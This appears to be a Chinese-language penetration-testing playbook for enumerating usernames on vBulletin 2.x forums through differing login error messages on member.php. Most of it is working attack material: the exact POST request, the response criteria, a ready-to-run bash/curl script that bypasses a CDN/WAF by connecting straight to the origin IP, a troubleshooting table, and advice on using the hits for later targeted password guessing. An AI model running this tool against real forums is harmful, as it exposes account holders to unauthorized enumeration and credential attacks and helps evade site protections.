# vBulletin 2.x 登录口用户名枚举（member.php?action=login）

## 1. 适用面 / 前置条件

- 论坛为 vBulletin **2.x**（实测 2.3.4，页脚 `Powered by: vBulletin Version 2.3.4`），配套 PHP 5.x（实测 PHP/5.2.6）。
- 入口：`POST /member.php?action=login`，该脚本匿名可达，**不需要 Cookie、不需要验证码、不需要任何令牌**。
- 即使全站强制登录、`register.php?action=signup` 返回「论坛已经禁止了新会员注册」也不影响枚举。
- 目标若在 CDN/WAF 后（例如外层云盾、origin 单挂在另一 IP），必须直连 origin 并带正确 Host/SNI，否则挑战页会污染差分。
- 不涉及凭据强度验证；拿到用户名后若要验证口令，按授权范围只做极少量默认口令尝试。

## 2. 请求

```http
POST /member.php?action=login HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded
Content-Length: ...

username=<CANDIDATE>&password=zzq29476wrong&action=login&url=%2F&s=
```

注意 `password` 用一个固定的错误值即可；`url=%2F`、`s=` 保持空/默认。

## 3. 判据（两路同时成立才算）

| 回显关键字 | 含义 | 实测参考 |
|---|---|---|
| `无效的用户名。请点击后退按钮，输入正确的用户名再重新尝试。` | 账号**不存在** | 200 / 5578B |
| `错误的密码。请点击后退按钮，输入正确的密码再重新尝试。请注意密码区分大小写。` | 账号**存在** | 200 / 5722B |

- 绝对不能只看 HTTP 状态码（都是 200）。
- 也不要只看 Content-Length：页面里若有时间戳/随机 sessionhash 会导致字节数漂移，**必须同时比对错误文案**。
- 建议先用 1 个随机名做基线（两次请求确认基线稳定），再打候选，避免把模板差异误判成账号差异。
- 顺带收获：默认口令 `admin/admin` 若返回「无效的用户名」，说明该实例没有名为 admin 的账号，别再围绕 admin 猜。

## 4. 最小脚本

```bash
#!/usr/bin/env bash
# 用法: ./vb_enum.sh <HOST> <ORIGIN_IP> names.txt
HOST="$1"; ORIGIN="$2"; LIST="$3"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
JUDGE=0

probe() {
  u="$1"
  body=$(curl -sS --noproxy '*' \
    --resolve "$HOST:443:$ORIGIN" \
    -A "$UA" \
    --data-urlencode "username=$u" \
    --data 'password=zzq29476wrong&action=login&url=%2F&s=' \
    "https://$HOST/member.php?action=login")
  len=$(printf '%s' "$body" | wc -c)
  if printf '%s' "$body" | grep -q '错误的密码'; then
    echo "EXISTS   $u  (len=$len)"
  elif printf '%s' "$body" | grep -q '无效的用户名'; then
    echo "NOUSER   $u  (len=$len)"
  else
    echo "UNKNOWN  $u  (len=$len)  <- 出现验证码/限速/模板变动，先停下排查"
  fi
}

# 基线：随机名必须落在 NOUSER
probe "zzq$(date +%s)"

while read -r name; do
  [ -z "$name" ] && continue
  probe "$name"
  sleep 4
done < "$LIST"
```

## 5. 失败/常见误判

| 现象 | 原因 |
|---|---|
| 两个候选返回完全相同的文案与字节数 | 版本不是 2.x / 已统一错误文案；不要硬报 |
| 全部返回 `UNKNOWN`，页面是 JS 挑战或 403 | 打到了 CDN/WAF，换 `--resolve` 直连 origin，或换可达出口 IP |
| 返回 429 / 「请稍后再试」 | 触发了限速；本手法原本无锁定，说明有 WAF 或后置防重 |
| 候选名里含特殊字符 | 用 `--data-urlencode`，否则行首空格、`&`、`+` 会破坏 body |
| 基线随机名居然回「错误的密码」 | 极不可能，通常是站点把错误文案改成了统一随机文案，此 oracle 失效 |

## 6. 输出价值

- 匿名批量判定账号存在性；命中名可与页面 footer 联系邮箱等公开信息交叉印证管理员身份。
- 在「唯一入口 + 无注册」的老论坛上，枚举结果是后续定向口令尝试的唯一低成本前置情报。
- 属于信息泄露（info-expose）类，单独不构成登录；报告时要写清「仅泄露账号存在性，未取得权限」。
